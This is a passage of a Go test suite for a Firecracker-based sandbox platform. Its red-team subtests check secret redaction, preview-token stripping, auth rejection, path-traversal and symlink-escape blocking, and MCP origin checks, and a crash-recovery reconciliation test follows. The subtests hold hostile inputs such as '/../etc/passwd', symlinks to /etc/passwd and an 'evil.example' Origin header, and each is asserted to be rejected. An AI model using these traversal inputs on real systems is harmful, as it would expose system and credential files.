		bodyStr := string(bodyBytes)
		require.Contains(t, bodyStr, "safe-marker=ok")
		require.Contains(t, bodyStr, egress.RedactedPlaceholder)
		require.NotContains(t, bodyStr, realSecret)
		require.NotContains(t, bodyStr, base64.StdEncoding.EncodeToString([]byte(realSecret)))
		require.NotContains(t, bodyStr, url.QueryEscape(realSecret))
		require.NotContains(t, bodyStr, hex.EncodeToString([]byte(realSecret)))
		require.Equal(t, egress.RedactedPlaceholder, resp.Header.Get("X-Echo-Raw"))
		require.Equal(t, egress.RedactedPlaceholder, resp.Header.Get("X-Echo-B64"))
	})

	t.Run("4_PreviewAuthCredentialStrippingAndStaleInstanceRejection", func(t *testing.T) {
		_, err := st.computeClient.CreatePreview(ctx, connect.NewRequest(&computev1.CreatePreviewRequest{
			SandboxId:  "sb-redteam",
			Port:       3000,
			Visibility: computev1.PreviewVisibility_PREVIEW_VISIBILITY_PRIVATE,
		}))
		require.NoError(t, err)

		tokPrevResp, err := st.computeClient.CreatePreview(ctx, connect.NewRequest(&computev1.CreatePreviewRequest{
			SandboxId:  "sb-redteam",
			Port:       3001,
			Visibility: computev1.PreviewVisibility_PREVIEW_VISIBILITY_TOKEN,
		}))
		require.NoError(t, err)
		prevToken := tokPrevResp.Msg.GetPreview().GetToken()
		require.NotEmpty(t, prevToken)

		reqMissing, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/check", http.NoBody)
		require.NoError(t, err)
		reqMissing.Host = "3000-sb-redteam.preview.example.com"
		respMissing, err := http.DefaultClient.Do(reqMissing)
		require.NoError(t, err)
		_ = respMissing.Body.Close()
		require.Equal(t, http.StatusUnauthorized, respMissing.StatusCode)

		reqWrongAuth, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/check", http.NoBody)
		require.NoError(t, err)
		reqWrongAuth.Host = "3000-sb-redteam.preview.example.com"
		reqWrongAuth.Header.Set("Authorization", "Bearer wrong-token")
		respWrongAuth, err := http.DefaultClient.Do(reqWrongAuth)
		require.NoError(t, err)
		_ = respWrongAuth.Body.Close()
		require.Equal(t, http.StatusUnauthorized, respWrongAuth.StatusCode)

		reqPriv, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/check", http.NoBody)
		require.NoError(t, err)
		reqPriv.Host = "3000-sb-redteam.preview.example.com"
		reqPriv.Header.Set("Authorization", "Bearer "+st.bearerToken)
		respPriv, err := http.DefaultClient.Do(reqPriv)
		require.NoError(t, err)
		var privEcho map[string]string
		require.NoError(t, json.NewDecoder(respPriv.Body).Decode(&privEcho))
		_ = respPriv.Body.Close()
		require.Equal(t, http.StatusOK, respPriv.StatusCode)
		require.Equal(t, sbUID, respPriv.Header.Get(preview.HeaderSandboxInstanceUID))
		require.Empty(t, privEcho["auth"])

		reqWrongTok, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/app?token=bad", http.NoBody)
		require.NoError(t, err)
		reqWrongTok.Host = "3001-sb-redteam.preview.example.com"
		respWrongTok, err := http.DefaultClient.Do(reqWrongTok)
		require.NoError(t, err)
		_ = respWrongTok.Body.Close()
		require.Equal(t, http.StatusUnauthorized, respWrongTok.StatusCode)

		reqTok, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/app?token="+prevToken+"&keep=1", http.NoBody)
		require.NoError(t, err)
		reqTok.Host = "3001-sb-redteam.preview.example.com"
		reqTok.Header.Set(preview.HeaderPreviewToken, prevToken)
		reqTok.Header.Set("Cookie", "bowl_preview_token="+prevToken+"; app_session=keepme")
		respTok, err := http.DefaultClient.Do(reqTok)
		require.NoError(t, err)
		var tokEcho map[string]string
		require.NoError(t, json.NewDecoder(respTok.Body).Decode(&tokEcho))
		_ = respTok.Body.Close()
		require.Equal(t, http.StatusOK, respTok.StatusCode)
		require.Empty(t, tokEcho["preview_hdr"])
		require.Equal(t, "app_session=keepme", tokEcho["cookie"])
		require.Equal(t, "keep=1", tokEcho["raw_query"])

		reqStaleUID, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/check", http.NoBody)
		require.NoError(t, err)
		reqStaleUID.Host = "3000-sb-redteam.preview.example.com"
		reqStaleUID.Header.Set("Authorization", "Bearer "+st.bearerToken)
		reqStaleUID.Header.Set(preview.HeaderExpectedInstanceUID, uuid.NewString())
		respStaleUID, err := http.DefaultClient.Do(reqStaleUID)
		require.NoError(t, err)
		_ = respStaleUID.Body.Close()
		require.Equal(t, http.StatusConflict, respStaleUID.StatusCode)
	})

	t.Run("5_E2BAuthAndPathTraversalSymlinkEscapeBlocked", func(t *testing.T) {
		e2bBase := st.endpoint + "/e2b/v1"

		for _, tc := range []struct {
			name   string
			header string
			value  string
		}{
			{name: "missing_auth"},
			{name: "wrong_api_key", header: "X-API-Key", value: "wrong-key"},
			{name: "wrong_bearer", header: "Authorization", value: "Bearer wrong-key"},
		} {
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, e2bBase+"/sandboxes", http.NoBody)
			require.NoError(t, err)
			if tc.header != "" {
				req.Header.Set(tc.header, tc.value)
			}
			resp, err := http.DefaultClient.Do(req)
			require.NoError(t, err)
			_ = resp.Body.Close()
			require.Equal(t, http.StatusUnauthorized, resp.StatusCode, "case=%s", tc.name)
		}

		writeOKReq, err := http.NewRequestWithContext(ctx, http.MethodPut, e2bBase+"/sandboxes/sb-redteam/files?path=/safe.txt", strings.NewReader("safe-content"))
		require.NoError(t, err)
		writeOKReq.Header.Set("X-API-Key", st.bearerToken)
		writeOKResp, err := http.DefaultClient.Do(writeOKReq)
		require.NoError(t, err)
		_ = writeOKResp.Body.Close()
		require.Equal(t, http.StatusOK, writeOKResp.StatusCode)

		for _, badPath := range []string{"/../etc/passwd", "/dir/../../etc/passwd", "..%2Fetc%2Fpasswd"} {
			getReq, reqErr := http.NewRequestWithContext(ctx, http.MethodGet, e2bBase+"/sandboxes/sb-redteam/files?path="+badPath, http.NoBody)
			require.NoError(t, reqErr)
			getReq.Header.Set("X-API-Key", st.bearerToken)
			getResp, doErr := http.DefaultClient.Do(getReq)
			require.NoError(t, doErr)
			_ = getResp.Body.Close()
			require.Equal(t, http.StatusBadRequest, getResp.StatusCode, "GET badPath=%s", badPath)

			putReq, reqErr := http.NewRequestWithContext(ctx, http.MethodPut, e2bBase+"/sandboxes/sb-redteam/files?path="+badPath, strings.NewReader("pwn"))
			require.NoError(t, reqErr)
			putReq.Header.Set("X-API-Key", st.bearerToken)
			putResp, doErr := http.DefaultClient.Do(putReq)
			require.NoError(t, doErr)
			_ = putResp.Body.Close()
			require.Equal(t, http.StatusBadRequest, putResp.StatusCode, "PUT badPath=%s", badPath)
		}

		wsDiskID := uuid.MustParse(sbInfo.GetWorkspaceDiskId())
		wsBranch := sbInfo.GetWorkspaceBranch()
		err = st.node.WithDisk(ctx, wsDiskID, func(ds *disk.DiskStore) error {
			if _, sErr := ds.Symlink(ctx, wsBranch, disk.RootIno, "escape_file", "/etc/passwd", 0, 0); sErr != nil {
				return sErr
			}
			_, sErr := ds.Symlink(ctx, wsBranch, disk.RootIno, "escape_dir", "/etc", 0, 0)
			return sErr
		})
		require.NoError(t, err)

		for _, symPath := range []string{"/escape_file", "/escape_dir/passwd"} {
			getReq, err := http.NewRequestWithContext(ctx, http.MethodGet, e2bBase+"/sandboxes/sb-redteam/files?path="+url.QueryEscape(symPath), http.NoBody)
			require.NoError(t, err)
			getReq.Header.Set("X-API-Key", st.bearerToken)
			getResp, err := http.DefaultClient.Do(getReq)
			require.NoError(t, err)
			_ = getResp.Body.Close()
			require.Equal(t, http.StatusForbidden, getResp.StatusCode, "GET symPath=%s", symPath)

			putReq, err := http.NewRequestWithContext(ctx, http.MethodPut, e2bBase+"/sandboxes/sb-redteam/files?path="+url.QueryEscape(symPath), strings.NewReader("pwn"))
			require.NoError(t, err)
			putReq.Header.Set("X-API-Key", st.bearerToken)
			putResp, err := http.DefaultClient.Do(putReq)
			require.NoError(t, err)
			_ = putResp.Body.Close()
			require.Equal(t, http.StatusForbidden, putResp.StatusCode, "PUT symPath=%s", symPath)
		}
	})

	t.Run("6_MCPStreamableHTTPRejectsCrossOriginAndWrongBearer", func(t *testing.T) {
		mcpURL := "http://" + st.mcpAddr + "/mcp"
		initPayload := `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26"}}`

		reqEvilOrigin, err := http.NewRequestWithContext(ctx, http.MethodPost, mcpURL, strings.NewReader(initPayload))
		require.NoError(t, err)
		reqEvilOrigin.Header.Set("Content-Type", "application/json")
		reqEvilOrigin.Header.Set("Origin", "https://evil.example")
		reqEvilOrigin.Header.Set("Authorization", "Bearer "+st.bearerToken)
		respEvilOrigin, err := http.DefaultClient.Do(reqEvilOrigin)
		require.NoError(t, err)
		_ = respEvilOrigin.Body.Close()
		require.Equal(t, http.StatusForbidden, respEvilOrigin.StatusCode)

		reqWrongBearer, err := http.NewRequestWithContext(ctx, http.MethodPost, mcpURL, strings.NewReader(initPayload))
		require.NoError(t, err)
		reqWrongBearer.Header.Set("Content-Type", "application/json")
		reqWrongBearer.Header.Set("Origin", "http://127.0.0.1:3000")
		reqWrongBearer.Header.Set("Authorization", "Bearer wrong-mcp-token")
		respWrongBearer, err := http.DefaultClient.Do(reqWrongBearer)
		require.NoError(t, err)
		_ = respWrongBearer.Body.Close()
		require.Equal(t, http.StatusUnauthorized, respWrongBearer.StatusCode)

		reqValid, err := http.NewRequestWithContext(ctx, http.MethodPost, mcpURL, strings.NewReader(initPayload))
		require.NoError(t, err)
		reqValid.Header.Set("Content-Type", "application/json")
		reqValid.Header.Set("Origin", "http://127.0.0.1:3000")
		reqValid.Header.Set("Authorization", "Bearer "+st.bearerToken)
		respValid, err := http.DefaultClient.Do(reqValid)
		require.NoError(t, err)
		body, readErr := io.ReadAll(respValid.Body)
		_ = respValid.Body.Close()
		require.NoError(t, readErr)
		require.Equal(t, http.StatusOK, respValid.StatusCode)
		require.Contains(t, string(body), `"bowl-mcp"`)
	})

	t.Run("7_StoppedAndRecreatedSandboxPreviewFailsClosed", func(t *testing.T) {
		_, err := st.computeClient.StopSandbox(ctx, connect.NewRequest(&computev1.StopSandboxRequest{
			SandboxId: "sb-redteam",
		}))
		require.NoError(t, err)

		reqStopped, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/check", http.NoBody)
		require.NoError(t, err)
		reqStopped.Host = "3000-sb-redteam.preview.example.com"
		reqStopped.Header.Set("Authorization", "Bearer "+st.bearerToken)
		respStopped, err := http.DefaultClient.Do(reqStopped)
		require.NoError(t, err)
		_ = respStopped.Body.Close()
		require.Equal(t, http.StatusServiceUnavailable, respStopped.StatusCode)

		_, err = st.computeClient.DeleteSandbox(ctx, connect.NewRequest(&computev1.DeleteSandboxRequest{
			SandboxId: "sb-redteam",
		}))
		require.NoError(t, err)

		recreated, err := st.computeClient.CreateSandbox(ctx, connect.NewRequest(&computev1.CreateSandboxRequest{
			SandboxId: "sb-redteam",
		}))
		require.NoError(t, err)
		require.NotEqual(t, sbUID, recreated.Msg.GetSandbox().GetSandboxInstanceUid())

		_, err = st.computeStore.PutPreviewRoute(ctx, computestore.PreviewRouteRecord{
			SandboxID:          "sb-redteam",
			SandboxInstanceUID: uuid.MustParse(sbUID),
			Port:               3002,
			Visibility:         computestore.PreviewVisibilityPrivate,
		})
		require.NoError(t, err)

		reqStaleRoute, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://"+st.previewAddr+"/stale", http.NoBody)
		require.NoError(t, err)
		reqStaleRoute.Host = "3002-sb-redteam.preview.example.com"
		reqStaleRoute.Header.Set("Authorization", "Bearer "+st.bearerToken)
		respStaleRoute, err := http.DefaultClient.Do(reqStaleRoute)
		require.NoError(t, err)
		_ = respStaleRoute.Body.Close()
		require.Equal(t, http.StatusConflict, respStaleRoute.StatusCode)
	})
}

func newC10CrashRecoveryManager(
	t *testing.T,
	node *disk.NodeStore,
	blkMgr *blk.Manager,
	computeStore *computestore.Store,
	netCtrl sandbox.NetworkController,
	clock *c7FakeClock,
	chrootBase, cgroupRoot, snapDir string,
) (mgr *sandbox.Manager, killAllFakeProcs func()) {
	t.Helper()
	logger := slog.New(slog.NewTextHandler(io.Discard, nil))

	var (
		mu      sync.Mutex
		procs   = make(map[string]*c8FakeVMProc)
		nextPID atomic.Int32
	)
	nextPID.Store(75000)

	startProc := func(args []string) (firecracker.ProcessHandle, error) {
		var vmID string
		for i := 0; i+1 < len(args); i++ {
			if args[i] == "--id" {
				vmID = args[i+1]
				break
			}
		}
		if vmID == "" {
			return nil, errors.New("missing --id")
		}
		rootDir := filepath.Join(chrootBase, "firecracker", vmID, "root")
		runDir := filepath.Join(rootDir, "run")
		if err := os.MkdirAll(runDir, 0o755); err != nil {
			return nil, err
		}
		apiSock := filepath.Join(runDir, "firecracker.socket")
		_ = os.Remove(apiSock)
		apiLn, err := net.Listen("unix", apiSock)
		if err != nil {
			return nil, err
		}
		memPayload := make([]byte, 3*uffd.DefaultPageSize)
		copy(memPayload, "C10-CRASH-PAGE-0")
		apiSrv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			raw, _ := io.ReadAll(r.Body)
			_ = r.Body.Close()
			var body map[string]any
			if len(raw) > 0 {
				dec := json.NewDecoder(bytes.NewReader(raw))
				dec.UseNumber()
				_ = dec.Decode(&body)
			}
			if r.Method == http.MethodGet && r.URL.Path == "/version" {
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]string{"firecracker_version": "1.17.0"})
				return
			}
			if r.Method == http.MethodPut && r.URL.Path == "/snapshot/create" {
				snapRel, _ := body["snapshot_path"].(string)
				memRel, _ := body["mem_file_path"].(string)
				snapType, _ := body["snapshot_type"].(string)
				_ = os.WriteFile(filepath.Join(rootDir, snapRel), []byte("vmstate-"+snapType+"-"+vmID), 0o600)
				_ = os.WriteFile(filepath.Join(rootDir, memRel), memPayload, 0o600)
			}
			w.WriteHeader(http.StatusNoContent)
		})}
		go func() { _ = apiSrv.Serve(apiLn) }()

		vsockPath := filepath.Join(rootDir, "v.sock")
		_ = os.Remove(vsockPath)
		vsockLn, err := net.Listen("unix", vsockPath)
		if err != nil {
			_ = apiSrv.Close()
			_ = apiLn.Close()
			return nil, err
		}
		vmCtx, vmCancel := context.WithCancel(context.Background())
		ctrlSrv := guestproto.NewControlServer(func(_ context.Context, method string, _ json.RawMessage) (any, error) {
			switch method {
			case guestproto.MethodPing:
				return guestproto.PingResponse{PID: 1, Ready: true, WorkspaceMounted: true}, nil
			case guestproto.MethodQuiesce:
				return guestproto.QuiesceResponse{Quiesced: true, CgroupFrozen: true, WorkspaceQuiesced: true, FSFrozen: true}, nil
			case guestproto.MethodThaw:
				return guestproto.ThawResponse{Thawed: true, FSThawed: true, WorkspaceResumed: true, CgroupThawed: true}, nil
			case guestproto.MethodPostRestore:
				return guestproto.PostRestoreResponse{Restored: true, WorkspaceRebound: true, FSThawed: true, CgroupThawed: true}, nil
			case guestproto.MethodMountWorkspace:
				return guestproto.MountWorkspaceResponse{Mounted: true}, nil
			default:
				return map[string]any{}, nil
			}
		}, guestproto.ControlServerOptions{})

		go func() {
			for {
				conn, aErr := vsockLn.Accept()
				if aErr != nil {
					return
				}
				go func(c net.Conn) {
					port, hErr := guestproto.AcceptHybridVsock(c)
					if hErr != nil {
						_ = c.Close()
						return
					}
					switch port {
					case guestproto.DefaultControlPort:
						_ = ctrlSrv.ServeConn(vmCtx, c)
					case guestproto.DefaultDataPort:
						m := guestproto.NewDataMux(c, guestproto.DataMuxOptions{
							MaxFrameBytes:   16 << 10,
							InitialWindow:   64 << 10,
							MaxStreamBuffer: 256 << 10,
						})
						<-vmCtx.Done()
						_ = m.Close()
					default:
						_ = c.Close()
					}
				}(conn)
			}
		}()

		proc := &c8FakeVMProc{
			pid:    int(nextPID.Add(1)),
			exitCh: make(chan struct{}),
			onKill: func() {
				vmCancel()
				_ = vsockLn.Close()
				_ = apiSrv.Close()
				_ = apiLn.Close()
			},
		}
		mu.Lock()
		procs[vmID] = proc
		mu.Unlock()
		return proc, nil
	}

	probe := firecracker.HostProbe{
		FirecrackerVersion: func(_ context.Context, _ string) (string, error) {
			return "Firecracker v1.17.0\nSupported API version: 1.17.0\n", nil
		},
		KernelRelease:    func() (string, error) { return "6.6.44-generic", nil },
		CheckCgroupV2:    func() error { return nil },
		DisableKSM:       func() error { return nil },
		CheckSchedCore:   func() error { return nil },
		IsolateCoreSched: func(_ int) error { return nil },
		DetectHostCPU: func() (firecracker.HostCPUInfo, error) {
			return firecracker.HostCPUInfo{Arch: firecracker.CPUArchAMD64, Vendor: firecracker.CPUVendorIntel}, nil
		},
	}

	driver := firecracker.NewDriver(firecracker.DriverOptions{
		Probe:      probe,
		CgroupRoot: cgroupRoot,
		ChrootPreparer: firecracker.ChrootPreparerFunc(func(_ context.Context, _ firecracker.VMSpec, l firecracker.ChrootLayout) error {
			return os.MkdirAll(filepath.Join(l.RootDir, "run"), 0o755)
		}),
		RestoreChrootPreparer: firecracker.RestoreChrootPreparerFunc(func(_ context.Context, _ firecracker.RestoreSpec, l firecracker.RestoreChrootLayout) error {
			return os.MkdirAll(filepath.Join(l.RootDir, "run"), 0o755)
		}),
		ProcessStarter: firecracker.ProcessStarterFunc(func(_ context.Context, _ string, args []string) (firecracker.ProcessHandle, error) {
			return startProc(args)
		}),
		APISocketTimeout: 3 * time.Second,
	})

	var mgrErr error
	mgr, mgrErr = sandbox.NewManager(sandbox.ManagerOptions{
		Node:              node,
		BlkManager:        blkMgr,
		ComputeStore:      computeStore,
		Driver:            driver,
		FirecrackerBin:    "/usr/bin/firecracker",
		JailerBin:         "/usr/bin/jailer",
		KernelPath:        "/var/lib/bowl/vmlinux",
		BaseEROFSPath:     "/var/lib/bowl/base.erofs",
		BaseMountMode:     firecracker.BaseMountModeVirtioPmem,
		CPUTemplatePolicy: firecracker.CPUTemplateAuto,
		ChrootBaseDir:     chrootBase,
		ParentCgroup:      "bowl",
		CgroupRoot:        cgroupRoot,
		DefaultVCPUs:      2,
		DefaultMemMiB:     512,
		SnapshotDir:       snapDir,
		GlobalBudget:      uffd.NewGlobalBudget(64 << 20),
		RestoreBackend:    firecracker.MemBackendUffd,
		Network:           netCtrl,
		SocketChown:       func(_ string, _, _ int) error { return nil },
		UFFDListenerFactory: func(socketPath string) (uffd.Listener, error) {
			if mkErr := os.MkdirAll(filepath.Dir(socketPath), 0o750); mkErr != nil {
				return nil, mkErr
			}
			if wErr := os.WriteFile(socketPath, nil, 0o600); wErr != nil {
				return nil, wErr
			}
			return newC7FakeUFFDListener(), nil
		},
		Logger: logger,
		Now:    clock.Now,
	})
	require.NoError(t, mgrErr)

	killAllFakeProcs = func() {
		mu.Lock()
		list := make([]*c8FakeVMProc, 0, len(procs))
		for _, p := range procs {
			list = append(list, p)
		}
		mu.Unlock()
		for _, p := range list {
			_ = p.Kill()
		}
	}
	return mgr, killAllFakeProcs
}

func TestC10Step77_CrashRecovery_RestartReconcilesOrphansAndWakesHibernated(t *testing.T) {
	ctx := context.Background()

	dir, err := os.MkdirTemp("/tmp", "c10cr-*")
	require.NoError(t, err)
	t.Cleanup(func() { _ = os.RemoveAll(dir) })

	nodeDir := filepath.Join(dir, "n")
	computeDir := filepath.Join(dir, "c")
	chrootBase := filepath.Join(dir, "j")
	cgroupRoot := filepath.Join(dir, "cg")
	snapDir := filepath.Join(dir, "snaps")
	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	clock := newC7FakeClock()

	node1, err := disk.OpenNode(disk.NodeOptions{DataDir: nodeDir, Logger: logger})
	require.NoError(t, err)
	blkDrv1 := newE2EBlkDriver()
	blkMgr1 := blk.NewManagerWithDeps(
		node1,
		func(diskID uuid.UUID, branch string, virtualSizeBytes uint64, readOnly bool, epoch uint64) blk.BlockBackend {
			return blk.NewNodeBackend(node1, diskID, branch, virtualSizeBytes, readOnly, epoch)
		},
		blkDrv1,
		logger,
	)
	store1, err := computestore.Open(computestore.Options{
		Dir:          computeDir,
		UIDPoolStart: 136000,
		UIDPoolEnd:   136200,
		Now:          clock.Now,
	})
	require.NoError(t, err)
	netCtrl1 := newC8InMemoryNetworkController(t, clock)
	mgr1, killFakeProcs1 := newC10CrashRecoveryManager(t, node1, blkMgr1, store1, netCtrl1, clock, chrootBase, cgroupRoot, snapDir)

	sbA, err := mgr1.CreateSandbox(ctx, sandbox.CreateSandboxRequest{
		SandboxID:   "sb-crash-running-a",
		NetworkMode: sandbox.NetworkModeEgress,
	})
	require.NoError(t, err)
	require.Equal(t, computestore.StateRunning, sbA.State)
	recA, err := store1.GetBySandboxID(ctx, "sb-crash-running-a")
	require.NoError(t, err)
	require.NotNil(t, recA.UblkDevID)
	require.NotEmpty(t, recA.TapName)
	require.NotEmpty(t, recA.ChrootDir)
	orphanUblkA := *recA.UblkDevID
	orphanTapA := recA.TapName
	orphanChrootA := recA.ChrootDir
	require.DirExists(t, orphanChrootA)

	orphanSpawningUblk := int32(99)
	orphanSpawningChroot := filepath.Join(chrootBase, "firecracker", "sb-crash-spawning")
	require.NoError(t, os.MkdirAll(orphanSpawningChroot, 0o755))
	_, err = store1.ReserveSpawnIntent(ctx, computestore.SpawnIntentRequest{
		SandboxID:   "sb-crash-spawning",
		NetworkMode: computestore.NetworkModeEgress,
		UblkDevID:   &orphanSpawningUblk,
		TapName:     "btapspawn99",
		SlotIPv4:    "100.64.0.199",
		ChrootDir:   orphanSpawningChroot,
	})
	require.NoError(t, err)

	sbB, err := mgr1.CreateSandbox(ctx, sandbox.CreateSandboxRequest{
		SandboxID:   "sb-hibernated-b",
		NetworkMode: sandbox.NetworkModeEgress,
	})
	require.NoError(t, err)
	require.NoError(t, node1.WithDisk(ctx, sbB.WorkspaceDiskID, func(ds *disk.DiskStore) error {
		ino, cErr := ds.Create(ctx, sbB.WorkspaceBranch, disk.RootIno, "state.txt", disk.ModeRegular|0o644, 0, 0)
		if cErr != nil {
			return cErr
		}
		_, wErr := ds.Write(ctx, sbB.WorkspaceBranch, ino.Ino, 0, []byte("survives-host-crash-v1"))
		return wErr
	}))

	hibResB, err := mgr1.HibernateSandbox(ctx, "sb-hibernated-b")
	require.NoError(t, err)
	require.Equal(t, computestore.StateHibernated, hibResB.State)
	require.NotEmpty(t, hibResB.HibernateSnapshotID)

	hibSnapRec, err := store1.GetSnapshot(ctx, hibResB.HibernateSnapshotID)
	require.NoError(t, err)
	require.FileExists(t, hibSnapRec.VMStatePath)
	require.FileExists(t, hibSnapRec.MemFilePath)

	orphanSnapDir := filepath.Join(snapDir, "snap-orphan-crash")
	require.NoError(t, os.MkdirAll(orphanSnapDir, 0o700))
	orphanSnapVMState := filepath.Join(orphanSnapDir, "vmstate")
	orphanSnapMem := filepath.Join(orphanSnapDir, "mem")
	require.NoError(t, os.WriteFile(orphanSnapVMState, []byte("orphan-vmstate"), 0o600))
	require.NoError(t, os.WriteFile(orphanSnapMem, []byte("orphan-mem"), 0o600))
	_, err = store1.CreateSnapshotIntent(ctx, computestore.CreateSnapshotIntentRequest{
		SnapshotID:         "snap-orphan-crash",
		SandboxID:          "sb-crash-running-a",
		SandboxInstanceUID: recA.SandboxInstanceUID,
		Kind:               computestore.SnapshotKindCheckpoint,
		MemMode:            computestore.SnapshotMemModeFull,
		RootFSDiskID:       sbA.RootFSDiskID,
		RootFSBranch:       sbA.RootFSBranch,
		RootFSCommitID:     uuid.New(),
		WorkspaceDiskID:    sbA.WorkspaceDiskID,
		WorkspaceBranch:    sbA.WorkspaceBranch,
		WorkspaceCommitID:  uuid.New(),
		VMStatePath:        orphanSnapVMState,
		MemFilePath:        orphanSnapMem,
		MemSizeMiB:         512,
		VCPUs:              2,
	})
	require.NoError(t, err)

	killFakeProcs1()
	require.NoError(t, store1.Close())
	require.NoError(t, node1.Close(ctx))

	node2, err := disk.OpenNode(disk.NodeOptions{DataDir: nodeDir, Logger: logger})
	require.NoError(t, err)
	blkDrv2 := newE2EBlkDriver()
	blkMgr2 := blk.NewManagerWithDeps(
		node2,
		func(diskID uuid.UUID, branch string, virtualSizeBytes uint64, readOnly bool, epoch uint64) blk.BlockBackend {
			return blk.NewNodeBackend(node2, diskID, branch, virtualSizeBytes, readOnly, epoch)
		},
		blkDrv2,
		logger,
	)
	store2, err := computestore.Open(computestore.Options{
		Dir:          computeDir,
		UIDPoolStart: 136000,
		UIDPoolEnd:   136200,
		Now:          clock.Now,
	})
	require.NoError(t, err)
	netCtrl2 := newC8InMemoryNetworkController(t, clock)
	mgr2, killFakeProcs2 := newC10CrashRecoveryManager(t, node2, blkMgr2, store2, netCtrl2, clock, chrootBase, cgroupRoot, snapDir)
	t.Cleanup(func() {
		stopCtx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		_ = mgr2.StopAll(stopCtx)
		killFakeProcs2()
		_ = blkMgr2.DetachAll(stopCtx)
		_ = store2.Close()
		_ = node2.Close(stopCtx)
	})

	var (
		cleanMu          sync.Mutex
		cleanedUblks     []int32
		cleanedTaps      []string
		cleanedSnapshots []string
	)
	osCleaner := computestore.NewOSOrphanCleaner(computestore.OSOrphanCleanerOptions{
		CgroupRoot:             cgroupRoot,
		AllowedChrootBaseDir:   chrootBase,
		AllowedSnapshotBaseDir: snapDir,
		UblkCleaner: func(_ context.Context, devID int32) error {
			cleanMu.Lock()
			cleanedUblks = append(cleanedUblks, devID)
			cleanMu.Unlock()
			return nil
		},
		TapCleaner: func(tCtx context.Context, tapName string) error {
			cleanMu.Lock()
			cleanedTaps = append(cleanedTaps, tapName)
			cleanMu.Unlock()
			return netCtrl2.CleanOrphanTAP(tCtx, tapName)
		},
		SnapshotCleaner: func(_ context.Context, rec computestore.SnapshotRecord) error {
			cleanMu.Lock()
			cleanedSnapshots = append(cleanedSnapshots, rec.SnapshotID)
			cleanMu.Unlock()
			return nil
		},
	})

	report, err := store2.ReconcileOrphans(ctx, computestore.CompositeOrphanCleaner{
		Sandbox:  osCleaner,
		Snapshot: osCleaner,
	})
	require.NoError(t, err)
	require.Equal(t, 3, report.Found)
	require.Equal(t, 3, report.Cleaned)
	require.Equal(t, 1, report.SnapshotsFound)
	require.Equal(t, 1, report.SnapshotsCleaned)

	require.Contains(t, cleanedUblks, orphanUblkA)
	require.Contains(t, cleanedUblks, orphanSpawningUblk)
	require.Contains(t, cleanedTaps, orphanTapA)
	require.Contains(t, cleanedTaps, "btapspawn99")
	require.Contains(t, cleanedSnapshots, "snap-orphan-crash")
	require.NoFileExists(t, orphanSnapVMState)
	require.NoFileExists(t, orphanSnapMem)
	require.NoDirExists(t, orphanChrootA)
	require.NoDirExists(t, orphanSpawningChroot)

	reconciledA, err := store2.GetBySandboxID(ctx, "sb-crash-running-a")
	require.NoError(t, err)
	require.Equal(t, computestore.StateOrphaned, reconciledA.State)

	reconciledSpawning, err := store2.GetBySandboxID(ctx, "sb-crash-spawning")
	require.NoError(t, err)
	require.Equal(t, computestore.StateOrphaned, reconciledSpawning.State)

	_, err = store2.GetSnapshot(ctx, "snap-orphan-crash")
	require.ErrorIs(t, err, computestore.ErrSnapshotNotFound)

	preservedB, err := store2.GetBySandboxID(ctx, "sb-hibernated-b")
	require.NoError(t, err)
	require.Equal(t, computestore.StateHibernated, preservedB.State)
	require.FileExists(t, hibSnapRec.VMStatePath)
	require.FileExists(t, hibSnapRec.MemFilePath)

	wokenB, err := mgr2.WakeSandbox(ctx, "sb-hibernated-b")
	require.NoError(t, err)
	require.Equal(t, computestore.StateRunning, wokenB.State)
	require.NotEmpty(t, wokenB.TapName)
	require.NotEmpty(t, wokenB.SlotIPv4)

	var restoredContent []byte
	err = node2.WithDisk(ctx, wokenB.WorkspaceDiskID, func(ds *disk.DiskStore) error {
		_, ino, lErr := ds.Lookup(ctx, wokenB.WorkspaceBranch, disk.RootIno, "state.txt")
		if lErr != nil {
			return lErr
		}
		res, rErr := ds.ReadBranchNode(ctx, wokenB.WorkspaceBranch, ino.Ino, 0, 1024)
		if rErr != nil {
			return rErr
		}
		restoredContent = res.Data
		return nil
	})
	require.NoError(t, err)
	require.Equal(t, "survives-host-crash-v1", string(restoredContent))
}
